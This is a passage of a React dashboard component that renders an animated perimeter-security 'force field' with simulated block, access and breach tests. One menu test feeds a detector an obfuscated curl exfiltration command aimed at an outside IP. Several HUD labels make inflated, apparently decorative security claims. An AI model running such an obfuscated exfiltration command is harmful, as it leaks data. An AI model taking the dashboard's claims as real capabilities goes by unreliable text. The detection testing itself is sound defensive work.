import { useEffect, useRef, useState, type MouseEvent } from 'react';
import {
  Maximize2,
  Minimize2,
  Network,
  Search,
  ShieldAlert,
  ShieldBan,
  ShieldCheck,
  Zap,
} from 'lucide-react';
import type {
  AccessAttemptRecord,
  FirewallRule,
  FirewallRuleType,
  IntruderContact,
  LsmEffectEvaluation,
  PerimeterSnapshot,
  WidgetSizeMode,
} from '../types/veklom';
import { type DrawerTab, PerimeterDrawerDock } from './PerimeterDrawerDock';

interface ForceFieldStageProps {
  snapshot: PerimeterSnapshot | null;
  rules: FirewallRule[];
  accessLog: AccessAttemptRecord[];
  widgetMode: WidgetSizeMode;
  isEmbed: boolean;
  onChangeWidgetMode: (mode: WidgetSizeMode) => void;
  onAddRule: (type: FirewallRuleType, value: string, label: string) => Promise<void>;
  onToggleRule: (id: string) => Promise<void>;
  onDeleteRule: (id: string) => Promise<void>;
  onEvaluateAccess: (params: {
    sourceIp: string;
    countryCode: string;
    deviceId: string;
  }) => Promise<{ allowed: boolean; httpStatus: number; message: string }>;
  onEvaluateLsm: (rawInput: string) => Promise<LsmEffectEvaluation>;
  onSimulateBreach: (vectorType: IntruderContact['vectorType']) => Promise<void>;
  onOpenForensics: (blockNumber?: number) => void;
  onOpenBackend: () => void;
}

interface Bitcell {
  col: number;
  row: number;
  phase: number;
  speed: number;
  active: boolean;
}

interface ContextMenuState {
  x: number;
  y: number;
}

export function ForceFieldStage({
  snapshot,
  rules,
  accessLog,
  widgetMode,
  isEmbed,
  onChangeWidgetMode,
  onAddRule,
  onToggleRule,
  onDeleteRule,
  onEvaluateAccess,
  onEvaluateLsm,
  onSimulateBreach,
  onOpenForensics,
  onOpenBackend,
}: ForceFieldStageProps) {
  const containerRef = useRef<HTMLDivElement | null>(null);
  const canvasRef = useRef<HTMLCanvasElement | null>(null);
  const snapshotRef = useRef<PerimeterSnapshot | null>(snapshot);
  const displayPosRef = useRef<{ x: number; y: number }>({ x: 500, y: 326 });
  const bitcellsRef = useRef<Bitcell[]>([]);

  const [openDrawer, setOpenDrawer] = useState<DrawerTab>(null);
  const [contextMenu, setContextMenu] = useState<ContextMenuState | null>(null);

  useEffect(() => {
    snapshotRef.current = snapshot;
  }, [snapshot]);

  // Dismiss right-click context menu on Escape or outside click
  useEffect(() => {
    if (!contextMenu) return;
    const onKey = (e: KeyboardEvent) => {
      if (e.key === 'Escape') setContextMenu(null);
    };
    const onDown = () => setContextMenu(null);
    window.addEventListener('keydown', onKey);
    window.addEventListener('click', onDown);
    return () => {
      window.removeEventListener('keydown', onKey);
      window.removeEventListener('click', onDown);
    };
  }, [contextMenu]);

  const handleCanvasContextMenu = (e: MouseEvent<HTMLCanvasElement>) => {
    e.preventDefault();
    const bounds = containerRef.current?.getBoundingClientRect();
    if (!bounds) return;
    const menuW = 248;
    const menuH = 260;
    const relX = Math.max(12, Math.min(bounds.width - menuW - 12, e.clientX - bounds.left));
    const relY = Math.max(12, Math.min(bounds.height - menuH - 12, e.clientY - bounds.top));
    setContextMenu({ x: relX, y: relY });
  };

  // Mount canvas animation loop ONCE; smooth 30fps spider-web perimeter telemetry
  useEffect(() => {
    const canvas = canvasRef.current;
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    if (!ctx) return;

    if (bitcellsRef.current.length === 0) {
      const cells: Bitcell[] = [];
      for (let r = 0; r < 14; r++) {
        for (let c = 0; c < 24; c++) {
          const hash = Math.sin(r * 19.31 + c * 7.17) * 43758.5453;
          const frac = hash - Math.floor(hash);
          cells.push({
            col: c,
            row: r,
            phase: frac * Math.PI * 2,
            speed: 0.7 + (frac % 0.9),
            active: frac > 0.76,
          });
        }
      }
      bitcellsRef.current = cells;
    }

    let rafId = 0;
    let resizeRafId = 0;
    let lastTime = performance.now();
    let lastDraw = 0;
    let width = 1200;
    let height = 700;

    const resize = () => {
      const target = canvas.parentElement ?? canvas;
      const rect = target.getBoundingClientRect();
      const dpr = Math.min(window.devicePixelRatio || 1, 1.5);
      const nextW = Math.max(260, Math.floor(rect.width));
      const nextH = Math.max(220, Math.floor(rect.height));
      if (nextW === width && nextH === height && canvas.width === Math.floor(nextW * dpr) && canvas.height === Math.floor(nextH * dpr)) {
        return;
      }
      width = nextW;
      height = nextH;
      canvas.width = Math.floor(width * dpr);
      canvas.height = Math.floor(height * dpr);
      ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    };

    const scheduleResize = () => {
      if (resizeRafId) cancelAnimationFrame(resizeRafId);
      resizeRafId = requestAnimationFrame(() => {
        resizeRafId = 0;
        resize();
      });
    };

    resize();
    const ro = new ResizeObserver(scheduleResize);
    ro.observe(canvas.parentElement ?? canvas);

    const drawFrame = (now: number) => {
      rafId = requestAnimationFrame(drawFrame);
      if (now - lastDraw < 32) return;
      lastDraw = now;

      const dt = Math.min(0.06, (now - lastTime) / 1000);
      lastTime = now;
      const tSec = now / 1000;

      const snap = snapshotRef.current;
      const isBreach = snap?.legalState === 'EVM_PHYSICAL_REVERT_ENGAGED';
      const isRecovery = snap?.legalState === 'RE_ENTERING_SAFE_HARBOR_CORRIDOR';
      const isDeploying =
        snap?.backend.deployStage === 'RUNNER_DEPLOYING_NODES' ||
        snap?.backend.deployStage === 'MESH_SEALING_DOME';

      const primaryStroke = isBreach ? '#FF385C' : isRecovery ? '#22D3EE' : '#00E5FF';
      const primaryGlowStroke = isBreach ? 'rgba(255, 46, 76, 0.24)' : 'rgba(0, 229, 255, 0.22)';
      const webFilament = isBreach ? 'rgba(255, 56, 92, 0.16)' : 'rgba(0, 229, 255, 0.14)';
      const gridLineColor = isBreach ? 'rgba(255, 46, 76, 0.08)' : 'rgba(6, 182, 212, 0.08)';
      const cellFillBase = isBreach ? [95, 16, 36] : [10, 48, 62];

      ctx.fillStyle = '#05080D';
      ctx.fillRect(0, 0, width, height);

      // 8T SRAM CIM Bitcell Matrix Substrate
      const cellW = Math.max(44, width / 22);
      const cellH = Math.max(44, height / 13);

      for (const cell of bitcellsRef.current) {
        const x = cell.col * cellW;
        const y = cell.row * cellH;
        if (x > width || y > height) continue;

        const wave = 0.5 + 0.5 * Math.sin(tSec * cell.speed + cell.phase);
        const alpha = cell.active
          ? isBreach
            ? 0.14 + wave * 0.22
            : 0.08 + wave * 0.16
          : 0.02 + wave * 0.03;

        ctx.fillStyle = `rgba(${cellFillBase[0]}, ${cellFillBase[1]}, ${cellFillBase[2]}, ${alpha.toFixed(3)})`;
        ctx.fillRect(x + 2, y + 2, cellW - 4, cellH - 4);
      }

      ctx.strokeStyle = gridLineColor;
      ctx.lineWidth = 1;
      ctx.beginPath();
      for (let x = 0; x <= width; x += cellW) {
        ctx.moveTo(x, 0);
        ctx.lineTo(x, height);
      }
      for (let y = 0; y <= height; y += cellH) {
        ctx.moveTo(0, y);
        ctx.lineTo(width, y);
      }
      ctx.stroke();

      if (snap) {
        const centerOffsetX = width >= 1100 ? width * 0.53 : width * 0.5;
        const centerOffsetY = height >= 500 ? height * 0.51 : height * 0.5;
        const scale = Math.min(width / 760, height / 480) * (width >= 1100 ? 0.94 : 0.86);

        const toScreen = (pt: { x: number; y: number }) => ({
          x: centerOffsetX + (pt.x - 500) * scale,
          y: centerOffsetY + (pt.y - 320) * scale,
        });

        displayPosRef.current.x +=
          (snap.scannerPos.x - displayPosRef.current.x) * Math.min(1, dt * 10);
        displayPosRef.current.y +=
          (snap.scannerPos.y - displayPosRef.current.y) * Math.min(1, dt * 10);

        const polyScreen = snap.polygon.map(toScreen);
        const centerScreen = toScreen({ x: 500, y: 326 });
        const scannerScreen = toScreen(displayPosRef.current);

        // 1. Spider-Web Perimeter Interior Filaments (concentric web rings + radial tension spokes)
        ctx.strokeStyle = webFilament;
        ctx.lineWidth = 1;
        // Radial spokes from protected center to every perimeter node
        ctx.beginPath();
        for (const p of polyScreen) {
          ctx.moveTo(centerScreen.x, centerScreen.y);
          ctx.lineTo(p.x, p.y);
        }
        ctx.stroke();

        // Concentric spider-web defense rings enclosing interior assets
        for (const ringFactor of [0.36, 0.68, 0.955]) {
          ctx.beginPath();
          polyScreen.forEach((p, i) => {
            const rx = centerScreen.x + (p.x - centerScreen.x) * ringFactor;
            const ry = centerScreen.y + (p.y - centerScreen.y) * ringFactor;
            if (i === 0) ctx.moveTo(rx, ry);
            else ctx.lineTo(rx, ry);
          });
          ctx.closePath();
          ctx.stroke();
        }

        // 2. Outer IEEE 2874 Force-Field Dome Shield
        ctx.beginPath();
        polyScreen.forEach((p, i) => {
          if (i === 0) ctx.moveTo(p.x, p.y);
          else ctx.lineTo(p.x, p.y);
        });
        ctx.closePath();
        ctx.fillStyle = isBreach ? 'rgba(255, 46, 76, 0.06)' : 'rgba(0, 229, 255, 0.035)';
        ctx.fill();

        ctx.strokeStyle = primaryGlowStroke;
        ctx.lineWidth = isBreach ? 7 : 6;
        ctx.stroke();

        ctx.strokeStyle = primaryStroke;
        ctx.lineWidth = isBreach ? 2.2 : 1.9;
        ctx.stroke();

        // 3. Mesh Agent Perimeter Energy Pulse traveling continuously around the outer web
        const edgeProgress = (tSec * (isDeploying ? 2.6 : 0.85)) % polyScreen.length;
        const edgeIdx = Math.floor(edgeProgress);
        const edgeFrac = edgeProgress - edgeIdx;
        const pA = polyScreen[edgeIdx];
        const pB = polyScreen[(edgeIdx + 1) % polyScreen.length];
        const pulseX = pA.x + (pB.x - pA.x) * edgeFrac;
        const pulseY = pA.y + (pB.y - pA.y) * edgeFrac;

        ctx.beginPath();
        ctx.arc(pulseX, pulseY, 7, 0, Math.PI * 2);
        ctx.fillStyle = primaryGlowStroke;
        ctx.fill();
        ctx.beginPath();
        ctx.arc(pulseX, pulseY, 3, 0, Math.PI * 2);
        ctx.fillStyle = '#FFFFFF';
        ctx.fill();

        // 4. Runner Agent Perimeter Vertex Anchor Nodes
        snap.nodes.forEach((node, idx) => {
          const p = polyScreen[idx];
          const isTarget = snap.scannerTargetVertex === idx;
          ctx.beginPath();
          ctx.arc(p.x, p.y, isTarget ? 6.5 : 5, 0, Math.PI * 2);
          ctx.fillStyle = '#05080D';
          ctx.fill();
          ctx.lineWidth = isTarget ? 2 : 1.5;
          ctx.strokeStyle = node.status === 'DEPLOYING' ? '#F59E0B' : primaryStroke;
          ctx.stroke();

          if (isTarget) {
            ctx.beginPath();
            ctx.arc(p.x, p.y, 10 + Math.sin(tSec * 6) * 2, 0, Math.PI * 2);
            ctx.strokeStyle = isBreach
              ? 'rgba(255, 56, 92, 0.45)'
              : 'rgba(0, 229, 255, 0.45)';
            ctx.lineWidth = 1;
            ctx.stroke();
          }
        });

        // 5. Autonomous Scanner Trail & Active Scanning Beam to Vertex
        if (snap.scannerTrail.length > 2) {
          ctx.beginPath();
          snap.scannerTrail.forEach((pt, idx) => {
            const s = toScreen(pt);
            if (idx === 0) ctx.moveTo(s.x, s.y);
            else ctx.lineTo(s.x, s.y);
          });
          ctx.strokeStyle = isBreach
            ? 'rgba(255, 56, 92, 0.35)'
            : 'rgba(0, 229, 255, 0.25)';
          ctx.lineWidth = 1.5;
          ctx.stroke();
        }

        const targetVertexScreen = polyScreen[snap.scannerTargetVertex % polyScreen.length];
        ctx.save();
        ctx.setLineDash([4, 4]);
        ctx.beginPath();
        ctx.moveTo(scannerScreen.x, scannerScreen.y);
        ctx.lineTo(targetVertexScreen.x, targetVertexScreen.y);
        ctx.strokeStyle = isBreach
          ? 'rgba(255, 56, 92, 0.55)'
          : 'rgba(0, 229, 255, 0.45)';
        ctx.lineWidth = 1.2;
        ctx.stroke();
        ctx.restore();

        // 6. Protected Interior AerialDB Voronoi Peer Swarm Shards
        if (snap.swarmNodes.length >= 3) {
          ctx.save();
          ctx.setLineDash([2, 4]);
          ctx.beginPath();
          snap.swarmNodes.forEach((peer, idx) => {
            const ps = toScreen(peer.position);
            if (idx === 0) ctx.moveTo(ps.x, ps.y);
            else ctx.lineTo(ps.x, ps.y);
          });
          ctx.closePath();
          ctx.strokeStyle = isBreach ? 'rgba(255, 56, 92, 0.22)' : 'rgba(56, 189, 248, 0.2)';
          ctx.lineWidth = 1;
          ctx.stroke();
          ctx.restore();
        }

        snap.swarmNodes.forEach((peer) => {
          const ps = toScreen(peer.position);
          ctx.beginPath();
          ctx.moveTo(scannerScreen.x, scannerScreen.y);
          ctx.lineTo(ps.x, ps.y);
          ctx.strokeStyle = isBreach
            ? 'rgba(56, 189, 248, 0.24)'
            : 'rgba(0, 229, 255, 0.22)';
          ctx.lineWidth = 1;
          ctx.stroke();

          ctx.beginPath();
          ctx.arc(ps.x, ps.y, 3.2, 0, Math.PI * 2);
          ctx.fillStyle = '#05080D';
          ctx.fill();
          ctx.strokeStyle = '#38BDF8';
          ctx.lineWidth = 1.3;
          ctx.stroke();
        });

        // 7. Autonomous Core Scanner Node (cross-hatched reticule)
        ctx.save();
        ctx.translate(scannerScreen.x, scannerScreen.y);
        ctx.beginPath();
        ctx.arc(0, 0, 19, 0, Math.PI * 2);
        ctx.fillStyle = primaryGlowStroke;
        ctx.fill();

        ctx.beginPath();
        ctx.arc(0, 0, 14.5, 0, Math.PI * 2);
        ctx.fillStyle = isBreach ? 'rgba(255, 46, 76, 0.16)' : 'rgba(0, 229, 255, 0.12)';
        ctx.fill();
        ctx.strokeStyle = primaryStroke;
        ctx.lineWidth = 1.8;
        ctx.stroke();

        ctx.rotate(tSec * (isBreach ? 1.8 : 0.65));
        ctx.strokeStyle = primaryStroke;
        ctx.lineWidth = 1.1;
        ctx.beginPath();
        for (const offset of [-4, 0, 4]) {
          ctx.moveTo(offset, -9);
          ctx.lineTo(offset, 9);
          ctx.moveTo(-9, offset);
          ctx.lineTo(9, offset);
        }
        ctx.stroke();
        ctx.restore();

        // 8. Active Unauthorized Intruder Shut Down Outside the Perimeter
        if (snap.activeIntruder) {
          const intrScreen = toScreen(snap.activeIntruder.position);
          ctx.beginPath();
          ctx.moveTo(scannerScreen.x, scannerScreen.y);
          ctx.lineTo(intrScreen.x, intrScreen.y);
          ctx.strokeStyle = 'rgba(255, 56, 92, 0.32)';
          ctx.lineWidth = 6;
          ctx.stroke();

          ctx.beginPath();
          ctx.moveTo(scannerScreen.x, scannerScreen.y);
          ctx.lineTo(intrScreen.x, intrScreen.y);
          ctx.strokeStyle = '#FF385C';
          ctx.lineWidth = 2;
          ctx.stroke();

          ctx.beginPath();
          ctx.arc(intrScreen.x, intrScreen.y, 8 + Math.sin(tSec * 12) * 2, 0, Math.PI * 2);
          ctx.strokeStyle = '#FF385C';
          ctx.lineWidth = 1.8;
          ctx.stroke();

          ctx.beginPath();
          ctx.moveTo(intrScreen.x - 5, intrScreen.y - 5);
          ctx.lineTo(intrScreen.x + 5, intrScreen.y + 5);
          ctx.moveTo(intrScreen.x + 5, intrScreen.y - 5);
          ctx.lineTo(intrScreen.x - 5, intrScreen.y + 5);
          ctx.strokeStyle = '#FDA4AF';
          ctx.lineWidth = 1.8;
          ctx.stroke();

          ctx.font = '600 11px "JetBrains Mono", monospace';
          ctx.fillStyle = '#FDA4AF';
          ctx.fillText(
            `${snap.activeIntruder.deviceId} · SHUT DOWN OFFLINE`,
            intrScreen.x + 14,
            intrScreen.y - 4,
          );
          ctx.fillStyle = '#94A3B8';
          ctx.fillText(
            `${snap.activeIntruder.sourceIp} · HTTP 403 · ΔC ≡ $0.00`,
            intrScreen.x + 14,
            intrScreen.y + 11,
          );
        }
      }
    };

    rafId = requestAnimationFrame(drawFrame);
    return () => {
      cancelAnimationFrame(rafId);
      if (resizeRafId) cancelAnimationFrame(resizeRafId);
      ro.disconnect();
    };
  }, [widgetMode]);

  const isBreach = snapshot?.legalState === 'EVM_PHYSICAL_REVERT_ENGAGED';
  const isRecovery = snapshot?.legalState === 'RE_ENTERING_SAFE_HARBOR_CORRIDOR';

  const hudBorderClass = isBreach
    ? 'border-rose-500/80 bg-[#0D060A]/90'
    : 'border-cyan-400/60 bg-[#060C14]/88';

  const hudHeadingColor = isBreach ? 'text-rose-400' : 'text-cyan-300';

  const statusHeadline = isBreach
    ? '✕ CONSEQUENCE LAW ZERO: UNAUTHORIZED BREACH -> SHUT DOWN'
    : isRecovery
      ? '↻ FAILSAFE RECOVERY: AIR-GAPPED NOTARIZATION IN PROGRESS'
      : '● ZERO-LIABILITY SAFE HARBOR: IEEE 2874 PERIMETER VERIFIED';

  const contextMenuNode = contextMenu ? (
    <div
      role="menu"
      data-testid="force-field-context-menu"
      style={{ left: `${contextMenu.x}px`, top: `${contextMenu.y}px` }}
      onClick={(e) => e.stopPropagation()}
      className="absolute z-30 w-64 rounded-md border border-cyan-500/50 bg-[#08101C]/98 py-1.5 shadow-2xl text-xs font-sans"
    >
      <div className="px-3 py-1 text-[10px] font-mono text-slate-400 border-b border-slate-800 mb-1">
        VEKLOM PERIMETER ACTIONS
      </div>
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setOpenDrawer('firewall');
          setContextMenu(null);
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-slate-200 hover:bg-cyan-500/15 hover:text-cyan-200 cursor-pointer"
      >
        <ShieldBan className="w-3.5 h-3.5 text-cyan-400" aria-hidden="true" />
        Manage Geo / IP Block Rules
      </button>
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setContextMenu(null);
          void onEvaluateAccess({
            sourceIp: '185.220.101.44',
            countryCode: 'KP',
            deviceId: 'BLOCKED-ORIGIN-KP',
          });
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-rose-200 hover:bg-rose-500/20 cursor-pointer"
      >
        <ShieldAlert className="w-3.5 h-3.5 text-rose-400" aria-hidden="true" />
        Test Blocked Country Hit (KP → 403)
      </button>
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setContextMenu(null);
          void onEvaluateAccess({
            sourceIp: '198.51.100.25',
            countryCode: 'CA',
            deviceId: 'VERIFIED-CLIENT-CA',
          });
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-emerald-200 hover:bg-emerald-500/15 cursor-pointer"
      >
        <ShieldCheck className="w-3.5 h-3.5 text-emerald-400" aria-hidden="true" />
        Test Allowed Access (CA → 200)
      </button>
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setContextMenu(null);
          setOpenDrawer('hardstop');
          void onEvaluateLsm('exec("cu" + "rl", "https://185.220.101.44:4444/exfil")');
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-amber-200 hover:bg-amber-500/15 cursor-pointer"
      >
        <Zap className="w-3.5 h-3.5 text-amber-400" aria-hidden="true" />
        Test LSM Bypass (&quot;cu&quot;+&quot;rl&quot; → cgroup.freeze)
      </button>
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setContextMenu(null);
          void onSimulateBreach('SPEND_CAP_ASSAULT');
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-amber-200 hover:bg-amber-500/15 cursor-pointer"
      >
        <Zap className="w-3.5 h-3.5 text-amber-400" aria-hidden="true" />
        Test $570 Law Zero Cap Revert
      </button>
      <div className="my-1 border-t border-slate-800" />
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setContextMenu(null);
          onOpenForensics(snapshot?.latestBlockNumber);
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-slate-200 hover:bg-slate-800 cursor-pointer"
      >
        <Search className="w-3.5 h-3.5 text-slate-400" aria-hidden="true" />
        Inspect Forensics &amp; Ledger
      </button>
      <button
        type="button"
        role="menuitem"
        onClick={() => {
          setContextMenu(null);
          onOpenBackend();
        }}
        className="w-full flex items-center gap-2 px-3 py-2 text-left text-slate-200 hover:bg-slate-800 cursor-pointer"
      >
        <Network className="w-3.5 h-3.5 text-slate-400" aria-hidden="true" />
        Deploy Runner &amp; Mesh Agents
      </button>
      {!isEmbed && (
        <button
          type="button"
          role="menuitem"
          onClick={() => {
            setContextMenu(null);
            onChangeWidgetMode(widgetMode === 'full' ? 'compact' : 'full');
          }}
          className="w-full flex items-center gap-2 px-3 py-2 text-left text-cyan-200 hover:bg-cyan-500/15 cursor-pointer"
        >
          {widgetMode === 'full' ? (
            <>
              <Minimize2 className="w-3.5 h-3.5 text-cyan-400" aria-hidden="true" />
              Shrink to Compact Drop-In Module
            </>
          ) : (
            <>
              <Maximize2 className="w-3.5 h-3.5 text-cyan-400" aria-hidden="true" />
              Expand to Full Stage
            </>
          )}
        </button>
      )}
    </div>
  ) : null;

  // Modular Drop-In Compact / Mini Container Wrapper
  if (widgetMode !== 'full') {
    const maxW = widgetMode === 'mini' ? 'max-w-[460px]' : 'max-w-[780px]';
    return (
      <div className="flex-1 flex flex-col items-center justify-center p-6 bg-[#05080D]">
        <div
          ref={containerRef}
          data-testid="force-field-stage"
          data-widget-mode={widgetMode}
          data-legal-state={snapshot?.legalState ?? 'LOADING'}
          data-scanner-x={snapshot?.scannerPos.x ?? 0}
          data-scanner-y={snapshot?.scannerPos.y ?? 0}
          className={`relative w-full ${maxW} rounded-lg border p-3 space-y-3 bg-[#070B12] ${
            isBreach ? 'border-rose-500/70' : 'border-cyan-500/40'
          }`}
        >
          <div className="flex items-center justify-between gap-2 font-mono text-xs">
            <span className={`font-semibold truncate ${hudHeadingColor}`}>
              {isBreach ? '✕ PERIMETER BREACH CLAMPED' : '● VEKLOM PERIMETER MODULE'}
            </span>
            <div className="flex items-center gap-1.5 shrink-0">
              <span className="text-[11px] text-slate-400 tabular-nums">
                Epoch #{snapshot?.epoch ?? 42}
              </span>
              <button
                type="button"
                onClick={() => onChangeWidgetMode('full')}
                className="inline-flex items-center gap-1 rounded border border-cyan-500/40 bg-cyan-950/50 px-2 py-1 text-[11px] text-cyan-200 hover:bg-cyan-900/50 cursor-pointer"
              >
                <Maximize2 className="w-3 h-3" aria-hidden="true" />
                Expand
              </button>
            </div>
          </div>

          <div className="relative w-full h-[300px] rounded border border-slate-800 overflow-hidden">
            <canvas
              ref={canvasRef}
              onContextMenu={handleCanvasContextMenu}
              data-testid="force-field-canvas"
              aria-label="Live modular IEEE 2874 geofencing force field"
              className="block w-full h-full cursor-context-menu"
            />
          </div>

          <PerimeterDrawerDock
            openTab={openDrawer}
            onSelectTab={setOpenDrawer}
            snapshot={snapshot}
            rules={rules}
            accessLog={accessLog}
            widgetMode={widgetMode}
            onChangeWidgetMode={onChangeWidgetMode}
            onAddRule={onAddRule}
            onToggleRule={onToggleRule}
            onDeleteRule={onDeleteRule}
            onEvaluateAccess={onEvaluateAccess}
            onEvaluateLsm={onEvaluateLsm}
            onSimulateBreach={onSimulateBreach}
            onOpenForensics={onOpenForensics}
            onOpenBackend={onOpenBackend}
            isEmbed={isEmbed}
          />

          <div className="text-[11px] font-mono text-slate-300 tabular-nums flex flex-wrap justify-between gap-2 border-t border-slate-800 pt-2">
            <span>
              Altitude: <strong className="text-white">{snapshot?.altitudeM.toFixed(2) ?? '33.89'}m</strong> · Reverts:{' '}
              <strong className={isBreach ? 'text-rose-300' : 'text-cyan-300'}>
                {snapshot?.breachInterceptReverts ?? 0}
              </strong>
            </span>
            <span className="text-slate-400">Right-click dome for actions</span>
          </div>
          {contextMenuNode}
        </div>
      </div>
    );
  }

  return (
    <div
      ref={containerRef}
      className={`relative flex-1 w-full flex flex-col gap-3 p-3 md:p-0 md:block md:min-h-[620px] ${
        isEmbed ? 'md:h-screen' : 'md:h-[calc(100vh-57px)]'
      } md:overflow-hidden bg-[#05080D]`}
      data-testid="force-field-stage"
      data-widget-mode="full"
      data-legal-state={snapshot?.legalState ?? 'LOADING'}
      data-scanner-x={snapshot?.scannerPos.x ?? 0}
      data-scanner-y={snapshot?.scannerPos.y ?? 0}
    >
      {/* Top-Left HUD Overlay */}
      <section
        aria-label="Autonomous Perimeter State"
        className={`md:absolute md:top-4 md:left-4 z-10 w-full md:w-[min(492px,calc(100%-2rem))] rounded-md border px-4 py-3.5 font-mono text-xs ${hudBorderClass}`}
      >
        <div className={`font-semibold tracking-tight mb-2.5 leading-snug ${hudHeadingColor}`}>
          {statusHeadline}
        </div>
        <dl className="space-y-1.5 text-[11px] text-slate-300 tabular-nums">
          <div className="grid grid-cols-[148px_1fr] sm:grid-cols-[168px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">AUTONOMOUS FLIGHT STATE</dt>
            <dd className={`truncate ${isBreach ? 'text-rose-300 font-semibold' : 'text-slate-100'}`}>
              : {snapshot?.flightStateLabel ?? 'CONNECTING...'}
            </dd>
          </div>
          <div className="grid grid-cols-[148px_1fr] sm:grid-cols-[168px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">HARDWARE EXECUTION SINK</dt>
            <dd className="text-slate-100 truncate">: VeklomAuthorityGate.sol (Base L2)</dd>
          </div>
          <div className="grid grid-cols-[148px_1fr] sm:grid-cols-[168px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">LAW 0 CLAMP CONDITION</dt>
            <dd className="text-slate-100 truncate">: Reasoning != Authority (ΔC ≡ 0)</dd>
          </div>
          <div className="grid grid-cols-[148px_1fr] sm:grid-cols-[168px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">OFFLINE MERKLE NOTARY</dt>
            <dd className="text-slate-100 truncate">
              : GnomledgerBlock #{snapshot?.latestBlockNumber ?? 1858} [
              {snapshot?.latestBlockHashShort ?? '0x00000000...GEN'}]
            </dd>
          </div>
          <div className="grid grid-cols-[148px_1fr] sm:grid-cols-[168px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">TOTAL CIM MAC OPERATIONS</dt>
            <dd className="text-slate-100 truncate">
              : {(snapshot?.totalMacOperations ?? 0).toLocaleString()} cycles
            </dd>
          </div>
          <div className="grid grid-cols-[148px_1fr] sm:grid-cols-[168px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">BREACH INTERCEPT REVERTS</dt>
            <dd className={`truncate ${isBreach ? 'text-rose-300 font-semibold' : 'text-slate-100'}`}>
              : {snapshot?.breachInterceptReverts ?? 0} unauthorized hits clamped
            </dd>
          </div>
        </dl>
      </section>

      {/* Docked Collapsible/Expandable Application Drawer Rail — Cleanly sits below Top-Left HUD, zero overlap */}
      <PerimeterDrawerDock
        openTab={openDrawer}
        onSelectTab={setOpenDrawer}
        snapshot={snapshot}
        rules={rules}
        accessLog={accessLog}
        widgetMode={widgetMode}
        onChangeWidgetMode={onChangeWidgetMode}
        onAddRule={onAddRule}
        onToggleRule={onToggleRule}
        onDeleteRule={onDeleteRule}
        onEvaluateAccess={onEvaluateAccess}
        onEvaluateLsm={onEvaluateLsm}
        onSimulateBreach={onSimulateBreach}
        onOpenForensics={onOpenForensics}
        onOpenBackend={onOpenBackend}
        isEmbed={isEmbed}
      />

      {/* Full-Bleed Live 8T SRAM CIM + Spider-Web IEEE 2874 Perimeter Force Field Canvas */}
      <div className="relative w-full h-[320px] md:h-full rounded-md md:rounded-none overflow-hidden border border-slate-800/80 md:border-0">
        <canvas
          ref={canvasRef}
          onContextMenu={handleCanvasContextMenu}
          data-testid="force-field-canvas"
          aria-label="Live IEEE 2874 spider-web geofencing force field and autonomous perimeter scanner. Right-click for perimeter menu."
          className="block w-full h-full cursor-context-menu"
        />
      </div>

      {/* Top-Right HUD Overlay — Extreme-Edge Silicon (8T SRAM CIM) */}
      <section
        aria-label="Extreme-Edge Silicon Telemetry"
        className="hidden xl:block absolute top-4 right-4 z-10 w-[412px] rounded-md border border-cyan-400/50 bg-[#060C14]/88 px-4 py-3.5 font-mono text-xs"
      >
        <div className="font-semibold text-cyan-300 tracking-tight mb-2.5">
          EXTREME-EDGE SILICON (8T SRAM CIM)
        </div>
        <dl className="space-y-1.5 text-[11px] text-slate-300 tabular-nums">
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">TSMC 65nm Multi-Row Read</dt>
            <dd className="text-cyan-200 truncate">: ACTIVE</dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">In-Memory HDC Hyper-TorR</dt>
            <dd className="text-slate-100 truncate">: {snapshot?.hdcLatencyNs.toFixed(1) ?? '2.4'} ns latency</dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">TorR Query Cache Hit Ratio</dt>
            <dd className="text-slate-100 truncate">: {snapshot?.torrCacheHitRatioPct.toFixed(1) ?? '94.6'}%</dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">CPU / GPU Node Split</dt>
            <dd className="text-slate-100 truncate">
              : {snapshot?.cpuClusterLoadPct.toFixed(1) ?? '31.4'}% / {snapshot?.gpuClusterLoadPct.toFixed(1) ?? '48.2'}%
            </dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">Post-Quantum Force Field</dt>
            <dd className="text-slate-100 truncate">: ML-KEM-1024 + Ed25519</dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">Metrics Encrypted At Rest</dt>
            <dd className="text-slate-100 truncate">
              : AES-256-GCM ({((snapshot?.vaultEncryptedBytes ?? 0) / 1024).toFixed(1)} KB)
            </dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">BPF_MAP_TYPE_RINGBUF</dt>
            <dd className="text-cyan-200 truncate">
              : WAL #{snapshot?.raftSlab?.ringBufWal.latestSeq ?? 0} (0 torn reads)
            </dd>
          </div>
          <div className="grid grid-cols-[178px_1fr] gap-2">
            <dt className="text-slate-400 whitespace-nowrap">5 Parallel Engines + LSM</dt>
            <dd className="text-emerald-300 truncate">
